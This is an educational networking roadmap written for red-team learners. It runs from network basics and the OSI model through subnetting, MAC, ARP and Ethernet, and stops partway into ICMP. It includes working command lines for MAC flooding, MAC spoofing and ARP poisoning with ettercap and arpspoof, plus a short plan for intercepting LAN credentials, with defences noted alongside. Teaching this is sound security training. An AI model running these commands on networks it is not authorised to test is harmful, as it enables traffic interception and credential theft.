# 🌐 Networking Roadmap — Cybersecurity / Red Team

> A complete roadmap from network fundamentals to scanning/enumeration, from packet analysis to Python scripts. Prepared from a cybersecurity/red team perspective.

## 📑 Table of Contents

1. [Network Fundamentals](#1-network-fundamentals)
2. [OSI Model](#2-osi-model)
3. [TCP/IP Model](#3-tcpip-model)
4. [IP Addressing](#4-ip-addressing)
5. [Subnetting](#5-subnetting)
6. [MAC Addressing](#6-mac-addressing)
7. [ARP](#7-arp-address-resolution-protocol)
8. [Ethernet](#8-ethernet)
9. [ICMP](#9-icmp-internet-control-message-protocol)
10. [TCP](#10-tcp-transmission-control-protocol)
11. [UDP](#11-udp-user-datagram-protocol)
12. [Ports](#12-ports)
13. [DNS](#13-dns-domain-name-system)
14. [DHCP](#14-dhcp-dynamic-host-configuration-protocol)
15. [HTTP](#15-http-hypertext-transfer-protocol)
16. [HTTPS](#16-https-http-secure)
17. [Routing](#17-routing)
18. [Switching](#18-switching)
19. [Firewalls](#19-firewalls)
20. [VPN](#20-vpn-virtual-private-network)
21. [Network Security](#21-network-security)
22. [Packet Analysis](#22-packet-analysis)
23. [Networking Tools](#23-networking-tools)
24. [Scanning & Enumeration](#24-scanning--enumeration)
25. [Networking Labs](#25-networking-labs)
26. [Practical Projects (Python)](#26-practical-projects-python)

---

## 1. Network Fundamentals

### What Is a Computer Network?

A network is a collection of **interconnected devices** for sharing resources (files, printers, internet connectivity). These devices (nodes) exchange **data** via cable, wifi, or fiber.

**Why it matters (for security):** Every network is an attack surface. The more devices, the more potential entry points.

### Network Types

| Type | Coverage | Example |
|---|---|---|
| **PAN** (Personal Area Network) | 1–10 meters | Bluetooth headset, smartwatch |
| **LAN** (Local Area Network) | Building/office | Home/office wifi |
| **MAN** (Metropolitan Area Network) | City | Municipal ISP infrastructure |
| **WAN** (Wide Area Network) | Country/continent | The internet itself, inter-branch corporate links |

**Red team perspective:** Being on a LAN (e.g., connecting to office wifi) is often the starting point for an **internal pentest** — attacks like ARP spoofing and lateral movement happen precisely within the LAN.

### Network Topologies

The physical/logical arrangement of devices:

- **Bus** — all devices connected to a single cable (outdated, a single point of failure can take down the whole network)
- **Star** — a central switch/hub, each device connects to it (most common, this is how offices are set up today)
- **Ring** — circular connection, data flows in one direction
- **Mesh** — each device connects to several others (high redundancy, used in WANs, military networks)
- **Hybrid** — a mix of several topologies (most common in the real world)

**Why it matters for security:** Knowing the topology is necessary for planning **lateral movement** — in a star topology, if you compromise the central switch you can see all traffic (e.g., via port mirroring).

### Client-Server vs Peer-to-Peer

**Client-Server:**
- A central server holds resources, clients send requests to it
- Example: Website (server) → browser (client)
- **Attack surface:** The server is a single point of failure, but easy to manage

**Peer-to-Peer (P2P):**
- Every node plays both the client and server role
- Example: Torrents, some blockchain networks
- **Attack surface:** No centralization, but any node itself can be a weakness (e.g., a malicious peer can spread malware to others)

### Network Devices

| Device | OSI Layer | Function | Security Note |
|---|---|---|---|
| **Hub** | Layer 1 | Repeats incoming signal to all ports (broadcast) | Very insecure — everyone sees all traffic (sniffing is easy) |
| **Switch** | Layer 2 | Forwards traffic to the correct port based on MAC address | Can be forced to act like a hub via CAM table overflow |
| **Router** | Layer 3 | Routes between different networks based on IP | Default credentials, misconfiguration are the most common weaknesses |
| **Bridge** | Layer 2 | Connects two LAN segments | Rarely used now (replaced by switches) |
| **Access Point** | Layer 1/2 | Connects wifi devices to the wired network | WPA2/3 misconfiguration, evil twin AP attacks |
| **Modem** | Layer 1 | Converts digital signal to analog (for ISP connection) | Usually combined with a router, default password risk |
| **Firewall** | Layer 3/4 (sometimes 7) | Filters traffic according to rules | Rule misconfiguration is the most common gap |

### Internet vs Intranet

- **Internet** — the public network connecting the whole world
- **Intranet** — a private network used within one organization (can be isolated from the internet or protected by a firewall)

**For red teamers:** Gaining access to an intranet (e.g., via VPN misconfiguration or phishing) is often the real objective — because internal systems (Active Directory, internal apps) hold the most valuable data.

### Performance Metrics

| Term | Meaning | Unit |
|---|---|---|
| **Bandwidth** | The network's **maximum** data transfer capacity | Mbps, Gbps |
| **Throughput** | The **actual** amount of data transferred in real time (always less than bandwidth) | Mbps |
| **Latency** | The **time** for data to travel from one point to another (delay) | ms |
| **Jitter** | The **variability** in latency (time difference between packets) | ms |
| **Packet Loss** | The percentage of sent packets that don't arrive | % |

**Practical analogy:** Bandwidth is the width of a road (how many cars fit), throughput is how many cars actually pass in real time, latency is how long one car takes to get from A to B.

**Security context:** DDoS attacks target exactly these metrics — aiming to drive throughput to zero or exhaust bandwidth.

### ✅ Key takeaways

1. Each device type operates at a different OSI layer → this is fundamental to understanding where each attack happens
2. Unlike a hub, a switch is "smart" but has its own weaknesses (CAM overflow)
3. Latency, throughput, jitter, packet loss — fundamental terms for network troubleshooting and DDoS analysis

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 2. OSI Model

A 7-layer conceptual model that standardizes how network communication happens. From top to bottom (7→1), remember it as: **"All People Seem To Need Data Processing"**

### Layer 7 – Application

**Purpose:** The interface between the user and the network — this is where applications themselves "talk"

**Protocols:** HTTP, HTTPS, FTP, SMTP, DNS, DHCP, SSH, Telnet

**Devices:** Layer 7 firewall (WAF), proxy servers

**Attacks:**
- SQL Injection, XSS — directly against web applications
- DNS spoofing
- Phishing (email over the application layer)
- HTTP request smuggling

**Security perspective:** Most attacks happen here, because this layer directly handles user data. WAFs exist to protect this layer.

### Layer 6 – Presentation

**Purpose:** Formatting, encryption, and compression of data — converting it into a form readable by the application

**Example:** SSL/TLS encryption, JPEG/PNG encoding, ASCII/Unicode

**Devices:** No specific device — these functions run inside the OS/application

**Attacks:**
- SSL/TLS weaknesses (downgrade attack, POODLE, BEAST)
- Exploitation of weak encryption algorithms

**Security perspective:** The TLS handshake happens at this layer — certificate forgery, MITM attacks belong here.

### Layer 5 – Session

**Purpose:** Creating, managing, and closing a session between two applications — tracking "who is talking to whom"

**Example:** NetBIOS, RPC, PPTP, session tokens

**Attacks:**
- Session hijacking
- Session fixation
- Cookie theft

**Security perspective:** In web app pentesting, "session management" testing belongs to this layer — weak session ID generation is often a critical vulnerability.

### Layer 4 – Transport

**Purpose:** End-to-end connection, reliable (or fast) delivery of data, separation of applications by port

**Protocols:** **TCP** (reliable, connection-oriented), **UDP** (fast, connectionless)

**Devices:** Layer 4 load balancer, firewall (port-based filtering)

**Attacks:**
- SYN Flood (exploits the TCP three-way handshake)
- UDP Flood
- Port scanning (Nmap operates at this layer)
- TCP Reset Attack

**Security perspective:** Nmap's port scan happens exactly at this layer — the answer to "which port is open, which service is running" is here.

### Layer 3 – Network

**Purpose:** **Routing** between different networks — logical addressing (IP) and selecting the best path

**Protocols:** IP (IPv4/IPv6), ICMP, IPSec, OSPF, BGP

**Devices:** **Router**, Layer 3 switch

**Attacks:**
- IP Spoofing
- ICMP Flood (Smurf attack)
- Route table manipulation
- BGP hijacking (large-scale)

**Security perspective:** Traceroute and ping operate at this layer. Many VPNs (IPSec) encrypt precisely at this layer.

### Layer 2 – Data Link

**Purpose:** Physical addressing (MAC) and frame delivery within the same network (LAN), error detection

**Protocols:** Ethernet, ARP, PPP, STP

**Devices:** **Switch**, Bridge, Access Point

**Attacks:**
- **ARP Spoofing/Poisoning** (the most classic LAN attack)
- MAC Flooding (CAM table overflow → switch acts like a hub)
- VLAN Hopping
- STP manipulation

**Security perspective:** This is the most active area of internal pentesting — after gaining access to the LAN, traffic interception (MITM) via ARP spoofing happens here.

### Layer 1 – Physical

**Purpose:** Transmission of raw bits (0s and 1s) through the physical medium (cable, air, fiber)

**Protocols/Standards:** Ethernet cabling, wifi radio signals, fiber optics

**Devices:** **Hub**, cable, signal repeater

**Attacks:**
- Cable tapping (physical eavesdropping)
- Jamming (disrupting the wifi signal)
- Rogue device connection (physical access)

**Security perspective:** Physical security (access to the server room, cable protection) is this layer's responsibility — often forgotten, but a real danger.

### 📊 Summary Table

| Layer | Name | Protocol Example | Device | Main Attack |
|---|---|---|---|---|
| 7 | Application | HTTP, DNS | WAF | SQLi, XSS |
| 6 | Presentation | TLS, JPEG | — | SSL downgrade |
| 5 | Session | NetBIOS, RPC | — | Session hijacking |
| 4 | Transport | TCP, UDP | Load balancer | SYN Flood |
| 3 | Network | IP, ICMP | Router | IP Spoofing |
| 2 | Data Link | Ethernet, ARP | Switch | ARP Spoofing |
| 1 | Physical | Cable, radio | Hub | Cable tapping |

### ✅ Key takeaways

1. **Encapsulation** — data gets a "header" at each layer going from Layer 7 down to 1 (this is what you'll see in packet analysis — in Wireshark)
2. Most real attacks concentrate at **Layers 2, 3, 4, and 7** — these are the layers red teams work with most
3. Each layer "trusts" the layer below it — so if Layer 2 is compromised, the layers above are also at risk

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 3. TCP/IP Model

If OSI is the **theoretical** 7-layer model, TCP/IP is the **practical** model the real-world internet runs on. It has only 4 layers and is simpler.

### Network Access Layer (Link Layer)

**Purpose:** Combines OSI's Layer 1 (Physical) + Layer 2 (Data Link) functions — physical transmission and addressing within the same network

**Protocols:** Ethernet, Wi-Fi (802.11), ARP, PPP

**Devices:** Switch, Hub, Access Point, cable

**Attacks:** ARP Spoofing, MAC Flooding, Wi-Fi jamming — everything explained at OSI Layer 2/1 applies here

**Note:** Some sources call this the "Link Layer," others "Network Interface Layer" — it's the same thing.

### Internet Layer

**Purpose:** Corresponds to OSI's Layer 3 (Network) — logical addressing (IP) and routing

**Protocols:** IP (IPv4/IPv6), ICMP, IGMP, IPSec

**Devices:** Router

**Attacks:** IP Spoofing, ICMP Flood, route manipulation

**Note:** This layer is the "brain" of the internet — it determines which path a packet takes from point A to point B.

### Transport Layer

**Purpose:** **Identical** to OSI's Layer 4 — end-to-end connection, reliability (TCP) or speed (UDP)

**Protocols:** TCP, UDP

**Attacks:** SYN Flood, UDP Flood, port scanning

**Note:** Nothing changes at this layer — same role as in OSI.

### Application Layer

**Purpose:** **Combines** OSI's Layer 5 (Session) + Layer 6 (Presentation) + Layer 7 (Application) functions

**Protocols:** HTTP, HTTPS, FTP, DNS, SMTP, SSH, DHCP — practically all "user-visible" protocols

**Attacks:** SQLi, XSS, session hijacking, SSL/TLS weaknesses — all concentrated in this single layer

**Note:** In the TCP/IP model, session and presentation don't appear as separate layers, because real protocols (e.g., HTTP) handle these functions internally.

### 📊 OSI vs TCP/IP Comparison

| OSI (7 layers) | TCP/IP (4 layers) |
|---|---|
| 7. Application | Application Layer |
| 6. Presentation | Application Layer |
| 5. Session | Application Layer |
| 4. Transport | Transport Layer |
| 3. Network | Internet Layer |
| 2. Data Link | Network Access Layer |
| 1. Physical | Network Access Layer |

**Main differences:**

| Feature | OSI | TCP/IP |
|---|---|---|
| Number of layers | 7 | 4 |
| Nature | Theoretical/educational model | Practical, real working model |
| Development | Model first, then protocols | Protocols first, then the model was described |
| Use | Teaching concepts, troubleshooting structure | The internet itself runs on this |
| Rigidity | Strict boundaries between layers | More flexible, layers sometimes overlap |

**Why the practical difference matters:** When analyzing a packet in Wireshark, or reading a CVE, it's often called a "Layer 7 attack" — this is OSI terminology. But real traffic moves over the TCP/IP stack. Knowing both is necessary because the industry uses both.

**Practical meaning for red teams:** If someone says "this is a Layer 4 attack," you know it's at the TCP/UDP level (e.g., SYN flood). If they say "Layer 7 attack," you know it's at the application level (e.g., HTTP flood, SQLi). This terminology is constantly used in CTFs, certification exams (CEH, OSCP, Security+), and real work environments.

### ✅ Key takeaways

1. TCP/IP = the practical, simplified version of OSI — 4 layers, the foundation of the real internet
2. The Application Layer in TCP/IP covers 3 OSI layers (5,6,7) — so a "Layer 7 attack" in TCP/IP terms is simply an "Application Layer attack"
3. Knowing both models matters: OSI for explaining concepts, TCP/IP for the real world

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 4. IP Addressing

### IPv4

**What it is:** A 32-bit address, made up of 4 octets (e.g., `192.168.1.1`), each octet ranging 0–255

**Structure:** `Network Part + Host Part` — the subnet mask separates these

**Number of addresses:** ~4.3 billion (2^32) — this is why IPv6 became necessary

### IPv6

**What it is:** A 128-bit address, made of 8 groups of hex digits (e.g., `2001:0db8:85a3:0000:0000:8a2e:0370:7334`)

**Shortening rules:**
- Consecutive zero groups can be replaced once with `::`: `2001:db8::8a2e:370:7334`
- Leading zeros in each group can be dropped: `0db8` → `db8`

**Number of addresses:** 2^128 — practically inexhaustible

**Security note:** IPv6 still isn't properly monitored in many environments — firewall rules focus on IPv4, so IPv6 can be a "forgotten" entry path (a real risk in dual-stack environments).

### Binary Basics

An IP address is actually binary, shown to humans in decimal:

```
192.168.1.1 → 11000000.10101000.00000001.00000001
```

Each octet = 8 bits = maximum 255 (2^8 - 1)

**Why it matters:** Subnetting is built on binary operations — understanding the subnet mask requires knowing binary.

### Public vs Private IP

| | Public IP | Private IP |
|---|---|---|
| **Visibility** | Directly visible on the internet | Only visible on the local network |
| **Assignment** | By the ISP | By the router (automatically) |
| **Range** | All remaining ranges | Shown below |

**Private IP ranges (RFC 1918):**
- `10.0.0.0 – 10.255.255.255` (Class A)
- `172.16.0.0 – 172.31.255.255` (Class B)
- `192.168.0.0 – 192.168.255.255` (Class C)

**Security perspective:** Private IPs can't be targeted directly from the internet — so NAT plays a sort of "natural firewall" role. But from the inside (once you're on the LAN), these are fully visible.

### Static vs Dynamic IP

- **Static** — manually assigned, doesn't change (common for servers, printers)
- **Dynamic** — automatically assigned by DHCP, may change over time

**Security note:** Critical systems with static IPs (domain controller, server) are easier to target because their addresses are fixed — once found during reconnaissance, they're always there.

### Loopback

`127.0.0.1` (IPv4) / `::1` (IPv6) — points to the device **itself**

**Use:** Local testing (`localhost`), an application communicating with itself

**Security note:** Some services listen only on loopback (`bind 127.0.0.1`) — this is a way of protecting against external attacks, but it can be bypassed via SSH tunneling/port forwarding.

### APIPA (Automatic Private IP Addressing)

**Range:** `169.254.0.0 – 169.254.255.255`

**When it appears:** When a DHCP server isn't found, Windows/some devices automatically assign themselves an address from this range

**Practical sign:** If you see `169.254.x.x` on a computer, there's a DHCP problem.

### Broadcast

**What it is:** A message sent to **all** devices on the network at the same time

**IPv4 broadcast address:** The last address of the network (e.g., `192.168.1.255`)

**Use:** ARP request, DHCP Discover

**Security note:** Broadcast traffic on a LAN is visible to everyone — a convenient environment for sniffing.

### Multicast

**What it is:** A message sent from one source to a **selected group** of devices at the same time

**IPv4 range:** `224.0.0.0 – 239.255.255.255`

**Use:** Video streaming, routing protocols (OSPF)

### Anycast

**What it is:** The same IP address exists physically in **more than one** location, and requests are routed to the **nearest** server

**Use:** CDNs, DNS root servers (Cloudflare, Google DNS `8.8.8.8` uses anycast)

### Unicast

**What it is:** A message sent from one source to **one** destination — the most common type of communication (95%+ of traffic)

### Reserved Addresses

| Range | Purpose |
|---|---|
| `0.0.0.0/8` | "This network" / unknown address |
| `127.0.0.0/8` | Loopback |
| `169.254.0.0/16` | APIPA |
| `224.0.0.0/4` | Multicast |
| `255.255.255.255` | Limited broadcast |

### 📊 Summary Table

| Type | Range/Example | Main Use |
|---|---|---|
| Unicast | Single address | Ordinary communication |
| Broadcast | `x.x.x.255` | ARP, DHCP Discover |
| Multicast | `224.0.0.0–239.x` | Streaming, routing |
| Anycast | Same IP distributed | CDN, DNS |
| Loopback | `127.0.0.1` | Local testing |
| APIPA | `169.254.x.x` | DHCP failure |

### ✅ Key takeaways

1. Private IPs aren't visible from the internet — NAT handles this, but they're fully open within the LAN
2. Seeing `169.254.x.x` is a sign of a DHCP problem — the first troubleshooting signal
3. Knowing binary is mandatory for subnetting — the decimal form of an IP address exists only for human convenience; the real calculation is in binary

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 5. Subnetting

### CIDR (Classless Inter-Domain Routing)

**What it is:** A way of expressing the subnet mask using a `/` notation — `192.168.1.0/24` means the first 24 bits are the network portion

**The old method (Classful):** Classes A/B/C were rigid (Class C = always /24). CIDR made this flexible — you can cut anywhere (`/25`, `/27`, etc.)

### Subnet Mask

**What it is:** A 32-bit number showing which part of the IP address is the **network** and which is the **host**

| CIDR | Subnet Mask | Binary (last octet) |
|---|---|---|
| /24 | 255.255.255.0 | 00000000 |
| /25 | 255.255.255.128 | 10000000 |
| /26 | 255.255.255.192 | 11000000 |
| /27 | 255.255.255.224 | 11100000 |
| /28 | 255.255.255.240 | 11110000 |
| /29 | 255.255.255.248 | 11111000 |
| /30 | 255.255.255.252 | 11111100 |

**How it works:** An **AND** operation between the IP and the subnet mask gives the network address.

### Wildcard Mask

**What it is:** The **inverse** of the subnet mask — used in Cisco ACLs

**Calculation:** `255.255.255.255 - Subnet Mask = Wildcard Mask`

Example: for `/24`, mask is `255.255.255.0` → wildcard is `0.0.0.255`

### Network Address, Broadcast Address, First/Last Host

**Example:** `192.168.1.0/26` (mask: `255.255.255.192`)

| Element | Value |
|---|---|
| Network Address | `192.168.1.0` (first address) |
| First Host | `192.168.1.1` |
| Last Host | `192.168.1.62` |
| Broadcast Address | `192.168.1.63` (last address) |

**Rule:** The network address and broadcast address are **not** used as hosts — so the number of usable hosts is always **2 less**.

### Number of Hosts

**Formula:** `2^(32-CIDR) - 2`

| CIDR | Host bits | Total addresses | Usable hosts |
|---|---|---|---|
| /24 | 8 | 256 | 254 |
| /25 | 7 | 128 | 126 |
| /26 | 6 | 64 | 62 |
| /27 | 5 | 32 | 30 |
| /28 | 4 | 16 | 14 |
| /29 | 3 | 8 | 6 |
| /30 | 2 | 4 | 2 |

**Note:** `/31` and `/32` are special cases (point-to-point links, single host) — the `-2` rule doesn't apply here.

### Practical Example — Step by Step

**Task:** Split `192.168.10.0/24` into 4 equal subnets.

**Step 1:** How many bits are needed for 4 subnets? `2^n ≥ 4` → n=2 bits needed

**Step 2:** New CIDR: `/24 + 2 = /26`

**Step 3:** Size of each subnet: `2^(32-26) = 64` addresses

**Step 4:** Subnets:

| Subnet | Network | First Host | Last Host | Broadcast |
|---|---|---|---|---|
| 1 | 192.168.10.0/26 | .1 | .62 | .63 |
| 2 | 192.168.10.64/26 | .65 | .126 | .127 |
| 3 | 192.168.10.128/26 | .129 | .190 | .191 |
| 4 | 192.168.10.192/26 | .193 | .254 | .255 |

### VLSM (Variable Length Subnet Mask)

**What it is:** The ability to create subnets of different sizes — some subnets within a network can be large, others small

**Why it's needed:** Fixed-size subnetting is wasteful. For example, giving `/24` (254 hosts) to 5 hosts means wasting 249 addresses.

**Example:**
- Office A (50 hosts) → `/26` (62 hosts)
- Office B (20 hosts) → `/27` (30 hosts)
- Point-to-point link (2 hosts) → `/30` (2 hosts)

A different size for each need — minimizes resource waste.

### Route Summarization (Route Aggregation)

**What it is:** Announcing several networks as **a single route** — shrinks the routing table

**Example:**
```
192.168.0.0/24
192.168.1.0/24
192.168.2.0/24
192.168.3.0/24
```
All of these can be summarized **in one line** as `192.168.0.0/22` (because the first 22 bits are shared).

**Practical benefit:** Reduces memory and CPU load on routers in BGP/OSPF, making routing faster.

### 🎯 Why subnetting is critical for cybersecurity

1. **Nmap scan preparation:** `nmap 192.168.1.0/24` — without knowing the subnet size, you won't know how many hosts you'll scan
2. **Network segmentation assessment:** During a pentest, you need to assess whether the client's network segmentation (subnetting) is properly done — weak segmentation makes lateral movement easier
3. **VLAN planning:** VLANs usually come with their own subnet — you can't understand VLAN design without understanding subnets

### ✅ Key takeaways

1. Host count formula: `2^(host bits) - 2` — the most frequently needed formula
2. The network and broadcast addresses are not used as hosts
3. VLSM — a technique for creating subnets of different sizes to reduce resource waste
4. Writing the subnet CIDR correctly in Nmap matters for scan effectiveness

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 6. MAC Addressing

### MAC Address Structure

**What it is:** A 48-bit physical address, burned into the network interface (NIC) at the factory — made of 6 octets, in hex format: `00:1A:2B:3C:4D:5E`

**Structure:**
```
00:1A:2B : 3C:4D:5E
[OUI-3]  : [Device Unique-3]
```
- First 3 octets (24 bits) — **OUI** (manufacturer)
- Last 3 octets (24 bits) — unique device number assigned by the manufacturer

### Vendor OUI

**What it is:** A unique identifier given to manufacturers by IEEE — the first half of the MAC address

**Practical use:** You can determine a device's manufacturer from its OUI (e.g., `00:50:56` = VMware). This is used during network reconnaissance to guess which devices (printer, server, IoT) are on the network.

```bash
macchanger -l | grep "00:50:56"
```

### Unicast / Multicast / Broadcast MAC

| Type | Marker | Example |
|---|---|---|
| **Unicast** | Last bit of first octet = 0 | `00:1A:2B:3C:4D:5E` |
| **Multicast** | Last bit of first octet = 1 | `01:00:5E:xx:xx:xx` |
| **Broadcast** | All bits are 1 | `FF:FF:FF:FF:FF:FF` |

### MAC Table / CAM Table

**What it is:** A table stored in the switch's memory — showing which MAC address is on which physical port

**How it's filled:** The switch learns the source MAC of an incoming frame and writes it to the table (`MAC Learning`)

**CAM Table Overflow attack:** Filling the table with fake MAC addresses → when the switch's memory fills up it goes into **fail-open** mode, starting to act like a hub → all traffic is sent to all ports → sniffing becomes possible

```bash
macof -i eth0   # CAM table flooding tool (part of the dsniff suite)
```

### MAC Spoofing

**What it is:** Replacing your own MAC address with another device's MAC

**Use (attack):** MAC filtering bypass, session hijacking, network access control (NAC) bypass

**Use (legit):** Privacy (some OSes give a random MAC on every wifi connection)

```bash
sudo macchanger -r eth0        # random MAC
sudo macchanger -m 00:11:22:33:44:55 eth0   # custom MAC
```

**Security note:** MAC filtering alone is a weak security measure — a MAC address can easily be spoofed, so it should be used together with strong authentication like 802.1X.

### ✅ Key takeaways

1. MAC = OUI (manufacturer) + unique device ID — OUI is useful in reconnaissance
2. CAM table overflow → switch acts like a hub → sniffing becomes easier
3. MAC spoofing is easy, don't rely on filtering

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 7. ARP (Address Resolution Protocol)

### How ARP Works

**Purpose:** Converting an IP address to a MAC address — because at Layer 2, devices only know each other by **MAC**, but applications work with IP

**Scenario:** Computer A wants to send a packet to `192.168.1.5`, but doesn't know its MAC address → the ARP process begins

### ARP Request

Computer A sends a **broadcast** (to the whole network): *"Who has the MAC address for 192.168.1.5?"*

```
Src MAC: A's MAC
Dst MAC: FF:FF:FF:FF:FF:FF (broadcast)
Payload: "Who has IP 192.168.1.5?"
```

**Every** device on the network receives this packet, but only the owner of `192.168.1.5` replies.

### ARP Reply

The owner of `192.168.1.5` sends a **unicast** reply: *"That's me, here's my MAC"*

```
Src MAC: 192.168.1.5's MAC
Dst MAC: A's MAC (directly)
Payload: "192.168.1.5 = 00:1A:2B:3C:4D:5E"
```

Computer A writes this reply into its own **ARP Cache**.

### ARP Cache

**What it is:** Temporary storage of learned IP↔MAC mappings — so you don't have to send an ARP request to the same address every time

```bash
arp -a          # Windows/Linux — show the cache
ip neigh show   # Linux (modern method)
```

**Duration:** Usually kept for a few minutes to a few hours (depends on the OS)

### Gratuitous ARP

**What it is:** A device sending an ARP reply **to itself**, without anyone asking

**Legit use:**
- When a device gets a new IP, it announces to the network "I'm here"
- In failover/HA systems (when two servers share the same IP)

**Attack use:** This exact mechanism forms the basis of ARP poisoning — a fake reply can be sent without anyone asking, because there is **no authentication** in the ARP protocol.

### Proxy ARP

**What it is:** A router giving an ARP reply **itself** on behalf of a device on another network — acting as if that device is right there

**Use:** Making two different subnets appear as the same Layer 2 domain (old technique, rarely used now)

**Security risk:** If not properly configured, it can weaken network segmentation

### ARP Spoofing / ARP Poisoning

**How it works:** The attacker sends fake ARP replies, for example:

```
"I am 192.168.1.1 (gateway), my MAC is: [attacker's MAC]"
```

The victim writes this fake information into its own ARP cache → all internet traffic (that should actually go to the gateway) is sent to the attacker → the attacker reads the traffic, modifies it, then forwards it to the real gateway (**MITM — Man-in-the-Middle**)

```bash
ettercap -T -M arp:remote /192.168.1.1// /192.168.1.5//
arpspoof -i eth0 -t 192.168.1.5 192.168.1.1
```

**Why it's possible:** There is **no authentication** in the ARP protocol — any device can say "it's me," and the protocol doesn't verify this.

### Detection Methods

| Method | How it works |
|---|---|
| **Static ARP entries** | Manually fixing the MAC address for critical devices (gateway) — makes spoofing impossible |
| **Dynamic ARP Inspection (DAI)** | On managed switches — checks ARP packets against a DHCP snooping table, blocks mismatches |
| **ARPwatch** | A tool monitoring ARP changes — warns when the same IP "jumps" to a different MAC |
| **Manual monitoring** | Regular checks with `arp -a` — checking whether the gateway MAC has changed |

```bash
arpwatch -i eth0   # logs ARP changes
```

### 🎯 Red Team Perspective

ARP spoofing is **one of the core techniques of internal pentesting**:

1. Gain access to the LAN (physical/wifi/VPN)
2. Present yourself as the gateway via ARP poisoning
3. Intercept all LAN traffic (with Wireshark)
4. Capture unencrypted credentials (HTTP, FTP, Telnet), or attempt SSL stripping

This is the main reason "getting on the LAN = game over" — which is why companies implement measures like 802.1X, DAI, and port security.

### ✅ Key takeaways

1. ARP has no authentication → this is its biggest weakness
2. ARP Request = broadcast, ARP Reply = unicast
3. Gratuitous ARP can be sent for legit reasons, but is also the basis of poisoning
4. Static ARP + DAI are the most effective defense methods

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 8. Ethernet

### Ethernet Frame

**What it is:** The main packet form carrying data at Layer 2 — an IP packet is "placed" inside the Ethernet frame (encapsulation)

### Frame Structure

```
| Preamble | Dst MAC | Src MAC | Type | Payload (Data) | FCS |
|  8 byte  | 6 byte  | 6 byte  |2 byte|  46–1500 byte  |4 byte|
```

| Field | Function |
|---|---|
| **Preamble** | Synchronizes the receiving device's clock (sync) |
| **Dst MAC** | Destination device's MAC address |
| **Src MAC** | Sender's MAC address |
| **Type/Length** | Indicates which protocol is at the next layer (e.g., `0x0800` = IPv4) |
| **Payload** | The actual data (the IP packet sits here) |
| **FCS** (Frame Check Sequence) | CRC checksum — checks whether the frame is corrupted |

### MTU (Maximum Transmission Unit)

**What it is:** The **maximum** payload size a frame can carry

**Standard Ethernet MTU:** 1500 bytes

**Why it matters:** Data larger than this must be fragmented. MTU mismatch is one of the most common causes of network problems (packet loss, slow connections).

```bash
ping -M do -s 1472 8.8.8.8   # MTU test (find the max size without fragmentation)
```

### Jumbo Frames

**What they are:** Frames larger than the standard 1500 bytes (usually up to 9000 bytes)

**Use:** In data centers, storage networks (iSCSI, NFS) — fewer frames = less overhead = higher performance

**Requirement:** **All** devices on the network (switch, NIC) must support jumbo frames, otherwise there will be packet loss.

### CSMA/CD (Carrier Sense Multiple Access with Collision Detection)

**What it is:** The traffic control mechanism of old Ethernet (hub-based, half-duplex)

**How it works:**
1. **Carrier Sense** — the device checks whether the line is free before sending
2. **Multiple Access** — many devices share the same medium
3. **Collision Detection** — if two devices send at the same time, a collision occurs, both stop, wait a random time, and retry

**Status today:** **Not used** in modern switch-based full-duplex networks — because each device has its own separate line, no collision occurs. Only relevant in old hub-based environments.

### Full Duplex vs Half Duplex

| | Half Duplex | Full Duplex |
|---|---|---|
| **Transmission** | One direction, in turn | Both directions at the same time |
| **Collision risk** | Yes (CSMA/CD needed) | No |
| **Environment** | Hub-based (old) | Switch-based (modern) |
| **Performance** | Low | High |
| **Analogy** | Walkie-talkie (one person talks while the other waits) | Phone call (both sides can talk at the same time) |

**Security note:** Duplex mismatch (one side full, the other half) seriously degrades network performance and is a commonly encountered troubleshooting problem.

### 🎯 Cybersecurity Perspective

- **Frame-level sniffing:** Wireshark displays all fields of the Ethernet frame — this is where Src/Dst MAC analysis starts
- **FCS/CRC manipulation:** In rare cases, corrupted frames can be used to bypass IDS/IPS
- **MTU-based attacks:** Old attacks like Ping of Death used abnormally-sized packets (now patched in most systems)

### ✅ Key takeaways

1. Ethernet frame = the Layer 2 carrier, the IP packet sits inside it
2. Standard MTU = 1500 bytes, jumbo frame = up to 9000 bytes
3. CSMA/CD is only relevant in half-duplex (hub) environments — practically irrelevant in modern switched networks

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 9. ICMP (Internet Control Message Protocol)

### Echo Request / Echo Reply

**What it is:** ICMP's most famous function — the basis of the `ping` command

**How it works:**
```
A → B: Echo Request (Type 8) — "Are you alive?"
B → A: Echo Reply (Type 0) — "Yes, I'm here"
```

```bash
ping 8.8.8.8
```

**Use:** Checking whether a host is "alive," measuring RTT (round-trip time)

### TTL Exceeded

**What it is:** Every IP packet has a **TTL** (Time To Live) field — it decreases by 1 with each router it passes through. When TTL reaches 0, the router drops the packet and sends a **"Time Exceeded" (Type 11)** message back to the sender.

**Why it exists:** To prevent infinite routing loops (so a packet doesn't circulate forever)

**Practical use:** This mechanism is precisely the operating principle of **traceroute**.

### Destination Unreachable

**Type 3** — sent when a packet can't be delivered to its destination, with several **codes** indicating the reason:

| Code | Reason |
|---|---|
| 0 | Network Unreachable |
| 1 | Host Unreachable |
| 3 | Port Unreachable |
| 13 | Communication Administratively Prohibited (blocked by a firewall!) |

**Security note:** Seeing Code 13 means a firewall is actively blocking the packet. This is valuable information during firewall reconnaissance.

### Traceroute

**How it works:** Uses the TTL Exceeded mechanism:

1. Send a packet with TTL=1 → the 1st router returns TTL Exceeded → the 1st hop is found
2. Send with TTL=2 → the 2nd router replies → the 2nd hop is found
3. This process continues until the destination is reached

This way, the **entire path** the packet takes through every router is learned.

```bash
traceroute 8.8.8.8    # Linux/Mac
tracert 8.8.8.8        # Windows
```

**Windows difference:** `tracert` uses ICMP, while Linux `traceroute` uses UDP (high port) by default — this can cause different behavior with firewalls.

### Path MTU Discovery

**What it is:** The sending host uses ICMP to find the **smallest MTU** along the path to the destination

**How it works:** A packet with the "Don't Fragment" (DF) bit set is sent. If any router along the path has a smaller MTU, instead of fragmenting the packet it returns a **"Fragmentation Needed" (Type 3, Code 4)** ICMP message, and the sender adjusts the packet size.

**Practical problem:** Some firewalls block all ICMP → this mechanism doesn't work → a "black hole" effect (packets silently disappear, no error message arrives).

### ICMP Attacks

| Attack | How it works |
|---|---|
| **Ping Flood** | Loading the target by sending many Echo Requests (simple DoS) |
